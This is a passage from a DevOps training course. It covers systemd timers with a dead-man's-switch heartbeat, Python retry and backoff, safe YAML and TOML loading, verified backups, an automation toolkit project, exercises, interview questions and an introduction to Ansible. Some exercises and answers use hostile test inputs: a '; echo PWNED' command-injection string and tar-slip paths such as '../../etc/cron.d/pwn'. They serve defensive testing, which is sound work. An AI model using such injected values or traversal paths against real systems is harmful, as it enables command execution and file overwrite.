- **Redact secrets before logging:** Never dump full HTTP headers (`Authorization:`), DB DSNs, or API tokens into logs!

## 4.4 Cron & `systemd` Timer Automation + Dead-Man's Switch (Topic 13)

```mermaid
flowchart LR
    T["systemd Timer (02:00 UTC + 10m Jitter, Persistent=true)"] --> RUN["Maintenance Wrapper (flock + timeout)"]
    RUN -- "Backup + SHA-256 + Restore Test" --> OK{"Exit 0?"}
    OK -- "Yes" --> PING["Heartbeat URL (Dead-Man's Switch / Healthchecks)"]
    OK -- "No" --> ALERT["Webhook Alert (Slack/PagerDuty, deduplicated)"]
    PING -. "Missed ping > 26h!" .-> PAGE["Alert: Backup SILENTLY Stopped!"]
```

> **Enterprise SRE Lesson — The "Silent Cron Death":**  
> Monitoring only *error alerts* misses the worst failure: **a backup job that stopped running entirely** (deleted crontab, disabled timer, dead host, expired disk mount!). Always pair critical backups with a **Dead-Man's Switch** heartbeat—alert when the *expected success ping does NOT arrive*!

**Cron Hygiene Checklist (when `systemd` timers aren't available):**
1. Define `SHELL=/bin/bash`, explicit `PATH=...`, and `MAILTO=""`.
2. Wrap with **`flock -n`**.
3. Log `stdout`/`stderr` to `logger -t <job>` (or a `logrotate`-managed file).
4. **Always run UTC** across all servers to avoid Daylight Saving Time double-runs or skipped 02:30 backups!

---

<!-- SOURCE: chapters/phase_04_automation/03_part3_python_api_json_yaml_ops.md -->

# Phase 04 (Part 3) — Python for DevOps, REST APIs, JSON/YAML, Backups, and Monitoring

## 4.5 Python Scripting for DevOps (Topic 14)

### A. Modern Python Ecosystem (`uv` `0.13.x`, `ruff` `0.17.8`, Python `3.14` / `3.13`)

Once automation involves **nested JSON/YAML, REST APIs, retries, checksums, concurrency, or unit tests**, **Python** replaces Bash decisively. Use **`uv`** (Astral) for reproducible, lightning-fast environments and lockfiles (`uv.lock`), plus **`ruff`** for sub-second linting and formatting:

```bash
uv init nexus-ops-cli && uv python pin 3.13
uv add httpx PyYAML
uv add --dev pytest ruff
uv run ruff check . && uv run pytest
```

**DevOps Python Golden Rules:**
1. **`subprocess.run([...], shell=False, check=True, timeout=60)`** — **NEVER** pass untrusted strings with `shell=True` (command injection!).
2. **`pathlib.Path`** over brittle string path concatenation.
3. **Explicit timeouts** on every network, socket, and subprocess call (Python's default HTTP timeout is **`None` — hangs forever!**).
4. **Structured `logging`** (never raw `print` for diagnostics; keep `stdout` strictly for `--json` data).
5. **Type hints + `argparse` + `--dry-run`** + clean exit codes (`0/1/2/3`).

## 4.6 REST API Automation with Retries & Backoff (Topic 15)

Distributed networks fail transiently (`502`, `503`, `504`, `429 Too Many Requests`, socket resets). Production API automation **never** retries blindly in a tight loop—it uses **exponential backoff with jitter**, honors **`Retry-After`**, and retries **only idempotent operations** (or calls carrying an `Idempotency-Key`!):

```python
# Production retry pattern (works with httpx or urllib; stdlib shown in Project 04!)
import random, time
import httpx

RETRYABLE_STATUSES = {429, 502, 503, 504}

def fetch_json_with_retry(url: str, *, retries: int = 3, timeout_s: float = 5.0) -> dict:
    with httpx.Client(timeout=timeout_s, follow_redirects=True) as client:
        for attempt in range(retries + 1):
            try:
                resp = client.get(url)
                if resp.status_code not in RETRYABLE_STATUSES:
                    resp.raise_for_status()
                    return resp.json()
                retry_after = float(resp.headers.get("Retry-After", 0) or 0)
            except (httpx.TimeoutException, httpx.TransportError):
                retry_after = 0.0
                if attempt == retries:
                    raise
            if attempt == retries:
                raise RuntimeError(f"Exhausted retries for {url}")
            delay = max(retry_after, (0.5 * (2 ** attempt)) + random.uniform(0.0, 0.25))
            time.sleep(delay)
```

## 4.7 JSON, TOML, and YAML Processing (Topic 16)

- **Shell JSON:** **`jq`** (`jq -er '.checks.memory.used_pct' health.json` — `-e` exits non-zero on `false`/`null`!).
- **Python TOML (stdlib since 3.11!):** `tomllib.loads(path.read_text("utf-8"))` — zero third-party dependency!
- **Python YAML:** **ALWAYS `yaml.safe_load()`** — **NEVER `yaml.load()`** (arbitrary Python object deserialization RCE!). Note also the **YAML 1.1 "Norway Problem"**: unquoted `NO`, `OFF`, `ON`, `YES` parse as booleans in PyYAML—always quote strings like `"no"`, `"1.10"`, `"on"`!

```bash
# Quick jq recipes every DevOps/AI engineer uses daily
jq -r '.findings[] | "\(.severity)\t\(.key)\t\(.detail)"' ssh_audit.json
jq 'select(.status >= 500) | {ts, uri, upstream, upstream_time}' /var/log/nginx/access.log
```

## 4.8 System Health Checks, Backup Automation, and Monitoring Scripts (Topics 17–19)

### The 3-2-1-1-0 Backup Rule (Industry Gold Standard)
- **3** copies of data (1 primary + 2 backups)
- **2** different storage media/tiers (e.g., local NVMe/LVM + S3 Object Storage)
- **1** off-site / cross-region copy
- **1** immutable / air-gapped copy (S3 Object Lock WORM — ransomware defense!)
- **0** errors on **automated restore verification** (**an untested backup is NOT a backup!**)

**Every Backup Artifact Must Have:**
1. Compressed archive (`.tar.gz` or `pg_dump -Fc` for databases — never tar live DB data files!).
2. Companion **SHA-256 checksum manifest** (`.sha256`).
3. **Retention policy** (e.g., keep 7 daily, 4 weekly, 6 monthly — pruned safely *only after* the new backup passes verification!).
4. **Automated dry-restore check** into a temp dir comparing file counts and SHA-256 digests!

**Monitoring Script Hygiene:** Emit Nagios/Icinga exit codes (`0/1/2/3`), deduplicate noisy alerts (suppress repeat alerts for a cooldown window), check **TLS certificate expiry days** (`< 21` warn, `< 7` crit), and include exact remediation hint links in every alert payload.

---

<!-- SOURCE: chapters/phase_04_automation/04_industry_tradeoffs_best_practices.md -->

# Phase 04 (Part 4) — Automation Best Practices, Industry Context, and Trade-Offs

## 4.9 Automation Best Practices (Topic 20)

1. **Idempotency:** Running a script 1 time or 10 times produces the **same final state** with zero duplicates or failures.
2. **`--dry-run` by default for destructive ops:** Show what *would* be deleted, restarted, or rotated before executing.
3. **Blast-radius caps:** Refuse to delete `> 50%` of backups or restart all replicas simultaneously; never run unchecked `rm -rf "${DIR}/"` (guard with `${DIR:?}`!).
4. **Secretless/externalized auth:** Read tokens from env vars or `0600` files (later AWS IAM/OIDC/Vault — Phases 07, 11, 15).
5. **Fail closed & loud:** Never swallow errors with `2>/dev/null || true` on critical steps.
6. **Test offline with fixtures & mocks:** Every automation repo deserves CI checks (`bash -n`, `shellcheck`, `ruff`, `pytest`/`unittest`).
7. **Automate the proven manual runbook** — *"automating a broken process just produces broken systems faster."*

## 4.10 Industry-Level Application (Section D)

| Org / Context | Typical Bash/Python Automation |
| :--- | :--- |
| **Startups** | Hybrid Bash + Python `systemd` timers: health probes, backups to S3, TLS expiry alerts, Slack webhooks |
| **SaaS** | Python CLI tools (`typer`/`argparse` + `httpx`) automating tenant provisioning, DB snapshots, incident bundles |
| **FinTech** | Signed, peer-reviewed, immutable audit-logged automation with dual-control approvals & WORM backup verification |
| **Cloud-Native** | Container entrypoints (short Bash), Kubernetes init/CronJob scripts (Python), graduating fleet config to Ansible (Phase 05) & Terraform (Phase 10) |
| **AI / ML Teams** | Python dataset validation, nightly eval runners, token/cost budget watchdogs, automated prompt-regression API probes |

## 4.11 Trade-Off Analyses (Section E)

### E.1 Bash vs. Python vs. Go vs. Ansible

| Dimension | **Bash 5.3** | **Python 3.13/3.14** | **Go** | **Ansible (Phase 05)** |
| :--- | :--- | :--- | :--- | :--- |
| **CLI orchestration** | **Best** | Good | Good | Best for multi-host idempotent state |
| **JSON/YAML & REST APIs** | Painful (`jq`/`curl` soup) | **Best** | Excellent | Good via modules |
| **Testing & types** | Hard | **Very strong** (`pytest`/`ruff`) | **Best** (compile-time!) | Molecule |
| **Distribution** | Pre-installed on Linux | Needs Python/venv/`uv` | **Single static binary** | Control node only (SSH agentless) |
| **Max comfortable size** | ~150 lines | Thousands of lines | Very large systems | Large multi-node fleets |

**Rule of Thumb:** Use **Bash** for thin OS glue (< ~150 lines); **Python** for APIs, backups, JSON/YAML, data, and testable CLIs; **Go** for high-concurrency shipped binaries/K8s operators; **Ansible** whenever configuring > 3 Linux servers consistently!

### E.2 `uv` vs. `pip`/`venv` vs. `Poetry`
- **`uv` (0.13.x):** 10–100× faster installs, unified Python version pinning + lockfile + venv + script runner (`uv run`). Default recommendation for new 2026 Python DevOps & AI projects.
- **`pip` + `venv`:** Zero extra install; fine inside ultra-minimal containers or legacy CI.
- **`Poetry`:** Mature lockfiles/publishing; slower than `uv`, still common in existing repos.

## 4.12 Production Best Practices Checklist (Section G)

- [ ] Scripts start with `#!/usr/bin/env bash` + `set -Eeuo pipefail` (Bash) or `argparse` + timeouts + `shell=False` (Python).
- [ ] All config loaded safely (`KEY=VALUE` / `json` / `tomllib` / `yaml.safe_load()` — zero `source`/`eval`/`yaml.load`).
- [ ] `flock` + `timeout` wrap every scheduled maintenance job; UTC timezone everywhere.
- [ ] **3-2-1-1-0 backup rule** enforced with SHA-256 manifest + **automated restore verification** before pruning old backups!
- [ ] Dead-Man's Switch heartbeat monitors silent job death.
- [ ] Alert payloads deduplicated with cooldowns and redacted logs.

---

<!-- SOURCE: chapters/phase_04_automation/05_project_04_automation_toolkit.md -->

# Phase 04 (Part 5) — Industry Project 04: NexusFlow Automated Server Maintenance & Backup Toolkit

> **Project Directory:** `projects/phase-04-automation-toolkit/`  
> **Builds On:** Phase 01 (`systemd` timers, `syshealth.sh`, `flock`, `nexusops`), Phase 02 (`api.nexusflow.example` health endpoints), Phase 03 (hooks, PR quality gates)  
> **Verified Baseline:** GNU Bash `5.3.20`, Python `3.12+`–`3.14` (`tomllib` stdlib, zero mandatory deps), `uv 0.13.x`, `ruff 0.17.8`

---

## 1. Business Scenario

**NexusFlow** now stores growing configuration sets, Nginx rulesets, and microservice states across compute nodes. Phase 01 checks host health, but **backups, SHA-256 verification, REST endpoint retries, TLS-expiry tracking, and alert deduplication** still depend on fragile ad-hoc scripts.

## 2. Business Problem

1. Untested backups silently corrupt or stop running altogether without raising an alert.
2. Pruning old backups *before* verifying the newest archive destroys the only recoverable copy.
3. Flaky HTTP `503`/`429` responses page engineers unnecessarily due to zero retry/backoff logic.
4. Repeating alert storms flood Slack during outages (no deduplication cooldown).
5. `yaml.load()` or `subprocess(..., shell=True)` creates RCE vulnerabilities inside ops scripts.

## 3. Project Objectives

Deliver a **hybrid Bash + Python** maintenance platform implementing:
- Safe multi-format config loading (`.toml` stdlib `tomllib`, `.json`, optional `.yaml` via `yaml.safe_load()`).
- Atomic `.tar.gz` backups with `.sha256` manifest, **tar-slip-safe dry-restore verification** (`filter="data"`), and **post-verify retention pruning**.
- REST endpoint probes with **exponential backoff + jitter + `Retry-After`**, plus TLS leaf certificate expiry calculation.
- File-backed **alert deduplication cooldown**.
- `flock` + `timeout` Bash orchestration wrapper firing a **Dead-Man's Switch heartbeat** only when all tasks succeed.

## 4. Functional Requirements

| ID | Requirement | Module |
| :--- | :--- | :--- |
| FR-01 | Parse TOML/JSON/YAML safely without code execution | `nexus_maint/config.py` |
| FR-02 | Atomic backup + `.sha256` + dry-restore + safe post-verify prune + `--dry-run` | `nexus_maint/backup.py` |
| FR-03 | HTTP probe with `429`/`502`/`503`/`504` retry/backoff + TLS days remaining | `nexus_maint/api_probe.py` |
| FR-04 | Alert cooldown deduplication + webhook sender (`--dry-run`) | `nexus_maint/alerting.py` |
| FR-05 | Unified JSON CLI (`backup`, `verify-backup`, `probe`) | `nexus_maint/cli.py` |
| FR-06 | `flock` + `timeout` wrapper + Dead-Man's Switch ping | `bin/run_maintenance.sh` |
| FR-07 | Daily `02:00 UTC` jittered `systemd` timer + sandboxed unit | `systemd/nexus-maintenance.*` |

## 5. Non-Functional Requirements

- **Security:** `shell=False`, `yaml.safe_load()`, tar-slip path-traversal defense (`filter="data"` + resolved-prefix check), `ProtectSystem=strict`, zero secrets in TOML.
- **Reliability:** Atomic temp-file rename (`replace()`), bounded execution timeouts (`300s`/`120s`), `flock -n` overlap prevention, Dead-Man's Switch heartbeat.
- **Maintainability:** Zero mandatory external deps for instant CI/local runs; full `pyproject.toml` ready for `uv`, `ruff`, and `pytest`.

## 6. Technology Selection

- **Bash** handles outer OS locking (`flock`), `timeout`, and heartbeat `curl` (glue layer, < 40 lines!).
- **Python** handles nested TOML/JSON/YAML, HTTP retries, SHA-256 hashing, safe tar extraction, JSON output, and `unittest`/`pytest` coverage.

## 7. Architecture Diagram

```mermaid
flowchart LR
    TMR["systemd Timer (02:00 UTC + 10m jitter, Persistent=true)"] --> SH["bin/run_maintenance.sh (flock -n + timeout)"]
    SH --> CLI["python -m nexus_maint.cli"]
    CFG["config/maintenance.toml (tomllib)"] --> CLI
    CLI --> BAK["backup.py: tar.gz.tmp -> atomic rename -> sha256 -> dry-restore -> prune"]
    CLI --> PRB["api_probe.py: backoff + jitter + Retry-After + TLS expiry"]
    CLI --> ALT["alerting.py: cooldown dedup -> webhook"]
    BAK & PRB -- "exit 0 ONLY" --> HB["Dead-Man's Switch Heartbeat Ping"]
    CLI --> JSON["stdout JSON / stderr JSON logs -> journald"]
```

## 8. Architecture Explanation

- **Atomic Write-Then-Verify-Then-Prune:** Backups write to `.tmp` first, rename atomically to `.tar.gz`, write `.sha256`, extract into a disposable temp directory via `_safe_extract()`, and **only then** prune archives beyond `retention_keep`.
- **Stderr vs. Stdout Discipline:** `logging.basicConfig(stream=sys.stderr)` keeps structured logs off `stdout`, so `python -m nexus_maint.cli probe ... | jq` never breaks.

## 9. Infrastructure Requirements

- Python `3.12+` (targeted for `3.13`/`3.14`), GNU Bash `5.2+`, `flock`/`timeout` (`util-linux`/`coreutils` on Linux), optional `uv 0.13.x` + `ruff 0.17.8` + `PyYAML` + `httpx`.

## 10. Complete Folder Structure

```text
projects/phase-04-automation-toolkit/
├── README.md
├── pyproject.toml
├── config/maintenance.toml
├── bin/run_maintenance.sh
├── nexus_maint/
│   ├── __init__.py
│   ├── config.py
│   ├── backup.py
│   ├── api_probe.py
│   ├── alerting.py
│   └── cli.py
├── systemd/
│   ├── nexus-maintenance.service
│   └── nexus-maintenance.timer
└── tests/
    └── test_maint_toolkit.py
```

## 11. Installation & 12–13. Source/Config Summary

```bash
# Zero-dependency run
cd projects/phase-04-automation-toolkit
python3 -m unittest discover -s tests -v
bash -n bin/run_maintenance.sh

# Modern uv workflow
uv sync --extra yaml --extra http
uv run ruff check . && uv run pytest
```
Full source and config files reside verbatim under `projects/phase-04-automation-toolkit/`.

## 14. Step-by-Step Implementation & 15. Execution Commands

```bash
python3 -m nexus_maint.cli backup --config config/maintenance.toml --dry-run
python3 -m nexus_maint.cli verify-backup --archive /var/backups/nexus/nexus-backup-20261223T020000Z.tar.gz
python3 -m nexus_maint.cli probe --config config/maintenance.toml
DRY_RUN=1 bash bin/run_maintenance.sh config/maintenance.toml
```

## 16. Testing and Validation

Verified offline against **Python 3.12.10** and **GNU Bash 5.3.20**:

```text
test_alert_deduplication_cooldown ... ok
test_api_probe_retries_transient_503_then_succeeds ... ok
test_backup_verify_tamper_detection_and_retention ... ok
test_config_loads_toml_and_json ... ok
Ran 4 tests in 3.006s — OK
BASH_SYNTAX_RC=0 (bin/run_maintenance.sh)
```

## 17. Failure Simulation Drills

1. **Checksum Tamper Test:** Flip 1 character in `.sha256` → `verify-backup` exits `2` (`verified: false`).
2. **Transient 503 Recovery:** Flaky server returns `503` on attempt 1, `200` on attempt 2 → probe succeeds (`attempts: 2`).
3. **Alert Storm Suppression:** Two alerts for same key within 600s → second suppressed cleanly.
4. **Silent Job Death Simulation:** Disable `nexus-maintenance.timer` → Dead-Man's Switch triggers alert after missed window.

## 18. Troubleshooting

- **`Backup verification FAILED — aborting prune!`:** Check disk space (`df -h`), I/O errors (`dmesg -T`), and source permissions—old backups remain intact!
- **`PyYAML is required`:** Install optional extra (`uv add PyYAML`) or switch config to `.toml`/`.json`.
- **Skipped overlapping run:** Inspect stale lock/hung `rsync` process holding `/run/lock/nexus-maint.lock` (`sudo lsof /run/lock/nexus-maint.lock`).

## 19. Security Implementation

- `yaml.safe_load()`, `subprocess(..., shell=False)`, tar-slip defense (`filter="data"` + resolved-path guard), `ProtectSystem=strict` `systemd` unit, zero secrets stored in `maintenance.toml`.

## 20. Performance Optimization

- Streaming 64 KiB SHA-256 reads (`iter(lambda: fh.read(65536), b"")`) handle multi-GB backups with constant RAM.
- Timer jitter (`RandomizedDelaySec=600`) eliminates fleet-wide 02:00 UTC disk/network spikes.

## 21. Cost Analysis

- **Tooling cost:** **$0**. Off-site backup storage cost depends on compressed size & S3 tier (e.g., S3 Standard-IA / Glacier Instant Retrieval — modeled in Phase 11 FinOps).

## 22. Production Deployment Strategy

Deploy across fleets with **Ansible (Phase 05)**, add off-site encrypted upload (`aws s3 cp` + **S3 Object Lock WORM** in Phase 11), and forward JSON logs/metrics to **Prometheus/Loki (Phase 14)**.

## 23. Final Deliverables & 24. Interview Discussion

Deliverables: complete Python package `nexus_maint`, Bash `flock`+`timeout` runner, `pyproject.toml`, `maintenance.toml`, `systemd` unit/timer, and passing unit tests (`4/4 OK`). Highlight in interviews: **3-2-1-1-0 backups**, **verify-before-prune**, **Dead-Man's Switch**, **tar-slip defense**, **exponential backoff + jitter**, and **why Bash wraps Python instead of doing JSON/HTTP itself**.

---

<!-- SOURCE: chapters/phase_04_automation/06_exercises_and_interviews.md -->

# Phase 04 (Part 6) — Practical Exercises and Interview Preparation

## 4.13 Hands-On Practical Exercises (Section H)

### Beginner Exercises
1. **Parameter Expansion Lab:** Rewrite a Bash script replacing `basename`, `dirname`, and `sed` suffix stripping with pure `${var##*/}`, `${var%/*}`, and `${var%.tar.gz}` expansions.
2. **Exit-Code Contracts:** Write a Bash script checking if a file exists and contains `"READY"`; return `0` (ready), `1` (missing keyword), `2` (usage error), and `3` (file missing).
3. **TOML vs. JSON Querying:** Use `jq` on `syshealth.sh --json` output and Python `tomllib` on `maintenance.toml` to extract nested keys without string splitting.
4. **Safe Subprocess Refactor:** Convert an unsafe `subprocess.run(f"ls {user_input}", shell=True)` snippet into `shell=False` list form and verify `; echo PWNED` is treated as a literal filename, not executed!

### Intermediate Exercises
5. **Add `Retry-After` Unit Test:** Extend `test_maint_toolkit.py` with a mock server returning HTTP `429` + `Retry-After: 0` before `200`, asserting retry succeeds on attempt 2.
6. **Check TLS Expiry Against Real HTTPS:** Call `api_probe.check_tls_days_remaining("https://example.com")` and print WARN (`< 21d`) or CRIT (`< 7d`).
7. **Implement Atomic Write Helper in Python:** Write a helper using `tempfile.NamedTemporaryFile(dir=dest.parent, delete=False)` + `os.replace()` guaranteeing readers never observe partial JSON state files.
8. **`flock` Overlap Drill:** Run two concurrent executions of a `sleep 10` job wrapped in `flock -n /tmp/test.lock` and prove the second exits cleanly immediately without running in parallel.

### Advanced Exercises
9. **Backup Restore Automation Drill:** Extend `backup.py` to support optional AES/GPG encryption before off-site upload, verify decryption + SHA-256 + file-by-file content hash match in a clean temp directory.
10. **Dead-Man's Switch Integration:** Wire `bin/run_maintenance.sh` to a local HTTP heartbeat collector that alerts if no ping arrives within 15 seconds when a backup intentionally fails.
11. **Tar-Slip Negative Security Test:** Craft an in-memory `tarfile` containing `../../evil.txt` and prove `_safe_extract()` raises `ValueError` instead of writing outside `dest`!
12. **CI Workflow Bridge:** Add a `ruff check` + `pytest` job running `projects/phase-04-automation-toolkit` inside a PR workflow copy using `actions/checkout@v7` and `uv`.

---

## 4.14 Interview Preparation (Section I)

### Fundamental Questions
**Q1. What is the difference between `${VAR:-default}` and `${VAR:?message}` in Bash?**  
*Answer:* `${VAR:-default}` substitutes a fallback value when `VAR` is unset or empty. `${VAR:?message}` immediately prints `message` to `stderr` and aborts the script—essential before destructive commands like `rm -rf "${BUILD_DIR:?}"/*`.

**Q2. Why should you NEVER use `yaml.load()` in Python or `subprocess.run(..., shell=True)` with dynamic input?**  
*Answer:* Unsafely configured `yaml.load()` can instantiate arbitrary Python objects (Remote Code Execution). `shell=True` invokes `/bin/sh -c`, turning characters like `;`, `|`, or `$(...)` inside inputs into shell command injection. Always use **`yaml.safe_load()`** and **`shell=False`** with an argument list.

**Q3. Why is `stdout` vs. `stderr` separation critical in DevOps CLI tools?**  
*Answer:* Keeping structured machine output (`--json`) on `stdout` and human/diagnostic logs on `stderr` lets tools compose safely in Unix pipelines (`tool --json | jq '.ok'`) without log lines corrupting JSON parsing.

### Intermediate Questions
**Q4. Explain the `3-2-1-1-0` backup strategy.**  
*Answer:* **3** copies, **2** distinct media/storage tiers, **1** off-site/off-region copy, **1** immutable/air-gapped copy (ransomware WORM protection), and **0** errors verified by automated restore tests.

**Q5. Why must API retries use exponential backoff with jitter instead of immediate fixed retries?**  
*Answer:* During partial outages, synchronized immediate retries amplify load into a **thundering herd / retry storm**, knocking recovering backends straight back down. Exponential backoff doubles delay per attempt, **jitter** randomizes clients apart, and honoring **`Retry-After`** respects server rate limits (`429`/`503`).

**Q6. What is a "tar-slip" vulnerability, and how do you prevent it in Python?**  
*Answer:* Malicious archives containing `../../etc/cron.d/pwn` entries overwrite files outside the extraction target. Prevent it by passing **`filter="data"`** (Python 3.12+) AND verifying every member's resolved destination path stays inside `dest.resolve()`.

### Advanced & Scenario-Based Questions
**Q7. Scenario: A critical nightly DB backup cron job failed silently for 3 weeks because someone deleted its entry during a server rebuild. How do you prevent this class of failure permanently?**  
*Answer:* Pair every critical periodic job with a **Dead-Man's Switch** heartbeat monitor (expected success ping every 24h; page immediately on *absence* of ping!), version-control schedules via Ansible/IaC (Phases 05 & 10) instead of manual `crontab -e`, and require automated restore drills on a schedule!

**Q8. Scenario: Your Python monitoring script hung for 14 hours on a single stalled endpoint, blocking all remaining checks. Root cause and fix?**  
*Answer:* Python HTTP libraries (`urllib`, `requests`) default to **no timeout (`None`)**! Always pass explicit connect/read timeouts, wrap outer batch jobs in OS `timeout --kill-after=10s`, and isolate independent endpoint probes with bounded concurrency (`ThreadPoolExecutor` / `asyncio`).

**Q9. Scenario: A Bash backup script runs `tar ... && prune_old`, and fills disk halfway through archiving, leaving a truncated `.tar.gz` with a matching filename. How do you harden it?**  
*Answer:* Write to a staging `.tmp` file, atomically rename (`mv`/`replace`) only after `tar` exits `0`, write `.sha256`, verify checksum + dry-restore extraction, and **prune oldest archives only after verification succeeds** (plus refuse to delete below `retention_keep`!).

**Q10. When do you switch from Bash to Python, and when from Python to Go or Ansible?**  
*Answer:* **Bash** for thin OS CLI glue (< ~150 lines); **Python (`uv`/`ruff`/`pytest`)** for APIs, JSON/YAML, retries, backup logic, and AI/ML pipelines; **Go** for fast single-binary distributed tools/K8s operators; **Ansible** for convergent, idempotent configuration across > 3 hosts (Phase 05!).

---

<!-- SOURCE: chapters/phase_04_automation/07_phase04_summary_and_references.md -->

# Phase 04 Summary, Checkpoints, and Handoff to Phase 05

## Topics Covered (All 20 of 20 Completed)

| # | Topic | Section |
| :---: | :--- | :---: |
| 1–10 | Bash 5.3 deep dive: variables, parameter expansion, operators, conditions, loops, functions/`local -n`, arrays, atomic file ops, traps, exit codes | 4.1 |
| 11–13 | Process automation (`flock`, `timeout`, `xargs -P`), structured logging, cron/`systemd` timers + Dead-Man's Switch | 4.2–4.4 |
| 14–16 | Python 3.13/3.14 (`uv 0.13`, `ruff 0.17.8`), REST API retry/backoff/`Retry-After`, JSON/`tomllib`/`yaml.safe_load()` | 4.5–4.7 |
| 17–19 | Health checks & TLS expiry, **3-2-1-1-0** verified backups, deduplicated monitoring/alerting | 4.8 |
| 20 | Automation best practices, industry patterns, Bash vs Python vs Go vs Ansible | 4.9–4.12 |

## Project 04 Deliverables
- **Project:** *NexusFlow Automated Server Maintenance & Backup Toolkit* (`projects/phase-04-automation-toolkit/`)
- **Artifacts:** `pyproject.toml`, `config/maintenance.toml`, `nexus_maint/{config,backup,api_probe,alerting,cli}.py`, `bin/run_maintenance.sh`, `systemd/nexus-maintenance.{service,timer}`, `tests/test_maint_toolkit.py` (`4/4 OK`, `bash -n` clean).
- **Handoff to Phase 05:** Manual per-host execution breaks down past 3 servers. **Phase 05 (Ansible and Configuration Management)** automates provisioning and converging *all* Phases 01–04 baselines across multi-node Linux fleets idempotently over SSH!

## Ready for Next Phase

Reply:

```text
CONTINUE TO PHASE 05
```

---

<!-- SOURCE: chapters/phase_05_ansible/01_part1_architecture_inventory_adhoc.md -->

# Phase 05 — Ansible and Configuration Management

> **Verified Phase 05 Baseline (December 2026):**  
> **Engine:** **`ansible-core 2.22`** (latest stable, Nov 2026; prior maintained `2.21`/`2.20`), **Ansible 13+** community bundle (Python 3.12–3.14 control nodes)  
> **Ecosystem:** FQCN modules (`ansible.builtin.*`, `ansible.posix.*`, `amazon.aws.aws_ec2`), **Molecule**, **`ansible-lint`** (`ansible-dev-tools`)  
> **Phase Project:** `projects/phase-05-ansible-fleet/` — *NexusFlow Multi-Node Linux Fleet Automation*

---

## 5.1 Configuration Management & Ansible Architecture (Topics 1–6)

### A. Fundamentals

Managing one Ubuntu server with Bash (Phase 01) works. Managing **50 servers** by SSHing in and running scripts breaks fast—hosts drift silently, half-failed runs leave snowflakes, and every engineer installs slightly different Nginx or OpenSSH settings. **Configuration management** enforces **declarative, idempotent desired state** continuously across fleets.

**Why Ansible dominates:**
- **Agentless push architecture:** Only the **control node** needs Ansible + Python; **managed nodes** only need **SSH** (or WinRM / AWS SSM) and **Python 3**. Zero daemons to upgrade, patch, or crash on every server!
- **Human-readable YAML + Jinja2:** Readable by developers, SREs, and auditors alike.
- **Idempotent modules:** Running `site.yml` twice produces `changed=0` on the second run.

### B. Agentless Execution Architecture Diagram

```mermaid
flowchart LR
    subgraph CN["Control Node (Laptop / CI Runner / AWX)"]
        ANS["ansible-playbook (ansible-core 2.22)"]
        INV["Inventory (Static YAML / aws_ec2 Dynamic)"]
        PB["Playbooks / Roles / Jinja2 / Vault"]
        ANS --> INV
        ANS --> PB
    end

    subgraph MN["Managed Nodes (Ubuntu 26.04 / RHEL 10 — NO Agent!)"]
        E1["edge-01 (nginx_edge + hardening)"]
        A1["app-01 (order-service + toolkit)"]
        A2["app-02 (catalog-service + toolkit)"]
    end

    ANS -- "SSH ControlMaster (Ed25519 / ProxyJump) + Python module push" --> E1
    ANS -- "SSH / Python module -> execute -> JSON result -> cleanup" --> A1
    ANS -- "SSH / AWS SSM plugin" --> A2
```

**Execution Lifecycle per Task:**
1. Ansible compiles the task + variables into a self-contained Python module payload (`ansiballz`).
2. Copies it over multiplexed SSH (`ControlMaster` + `pipelining = True`) to a temp path on the managed node.
3. Executes it via remote Python, reads JSON status (`changed`, `failed`, facts), and deletes the temp payload.

## 5.2 Inventories, Ad-Hoc Commands, and Modules (Topics 7–9)

Prefer **YAML inventories** over legacy INI for clarity with nested groups, lists, and host/group variables (`inventories/lab/group_vars/<group>.yml`). Always write **FQCNs** (`ansible.builtin.apt`, `ansible.builtin.template`, `ansible.builtin.systemd_service` — never short deprecated names like `apt:` or `service:`!).

```bash
# Inspect resolved inventory graph & effective variables
ansible-inventory -i inventories/lab/hosts.yml --graph
ansible-inventory -i inventories/lab/hosts.yml --host edge-01

# Ad-hoc operational commands (quick fleet inspection — NEVER replace playbooks!)
ansible -i inventories/lab/hosts.yml all -m ansible.builtin.ping
ansible -i inventories/lab/hosts.yml app -m ansible.builtin.command -a "uptime"
ansible -i inventories/lab/hosts.yml all -b -m ansible.builtin.apt -a "update_cache=yes" --check
```

> **Security Rule:** Keep **`host_key_checking = True`** in `ansible.cfg` in production! Disabling it invites MITM attacks on SSH connections. Distribute known host keys via signed SSH host certs or bastion inventory verification.

---

<!-- SOURCE: chapters/phase_05_ansible/02_part2_playbooks_vars_jinja_handlers.md -->

# Phase 05 (Part 2) — Playbooks, Variables, Conditions, Loops, Templates, and Handlers

## 5.3 Playbooks, Tasks, and Variable Precedence (Topics 10–12)

A **playbook** is an ordered list of **plays**, each mapping a group of inventory hosts to **tasks** (or **roles**).

**Practical Variable Precedence (Lowest → Highest — memorize the key tiers!):**
1. Role `defaults/main.yml` *(designed to be overridden!)*
2. Inventory `group_vars/all.yml` → `group_vars/<group>.yml` → `host_vars/<host>.yml`
3. Play `vars:` / `vars_files:`
4. Task `vars:` & `set_fact`
5. Role `vars/main.yml` *(hard to override—reserve for constants!)*
6. Extra vars (`-e key=val` CLI) — **always wins everything!**

```yaml
- name: Harden and configure edge tier
  hosts: edge
  become: true
  gather_facts: true
  vars:
    nginx_worker_connections: 4096
  tasks:
    - name: Install nginx and nftables on Debian/Ubuntu
      ansible.builtin.apt:
        name: [nginx, nftables, chrony]
        state: present
        update_cache: true
        cache_valid_time: 3600
      when: ansible_facts['os_family'] == 'Debian'
```

## 5.4 Conditions, Loops, Jinja2 Templates, and Handlers (Topics 13–16)

- **Conditions (`when:`):** Evaluate Jinja2 expressions *without* extra `{{ }}` (`when: ansible_facts['os_family'] == 'Debian'`).
- **Loops (`loop:`):** Replaced legacy `with_items`. Use `loop_control: { label: "{{ item.name }}" }` when iterating dicts so terminal logs stay readable (and add `no_log: true` when looping over secrets!).
- **Jinja2 Templates (`.j2`):** Render config files dynamically with `# {{ ansible_managed }}` headers and **syntax validation BEFORE replacing live configs** (`validate: "sshd -t -f %s"` or `validate: "nginx -t -c %s"`!).
- **Handlers (`notify:`):** Run **once at the end of a play** *only if* a notifying task reported `changed`. Use `ansible.builtin.meta: flush_handlers` when downstream tasks depend on an immediate reload!

```yaml
- name: Deploy hardened OpenSSH drop-in with pre-flight validation
  ansible.builtin.template:
    src: 99-nexus-hardening.conf.j2
    dest: /etc/ssh/sshd_config.d/01-nexus-hardening.conf
    owner: root
    group: root
    mode: "0644"
    validate: "/usr/sbin/sshd -t -f %s"
  notify: Reload ssh

# Inside handlers/main.yml:
- name: Reload ssh
  ansible.builtin.systemd_service:
    name: ssh
    state: reloaded
```

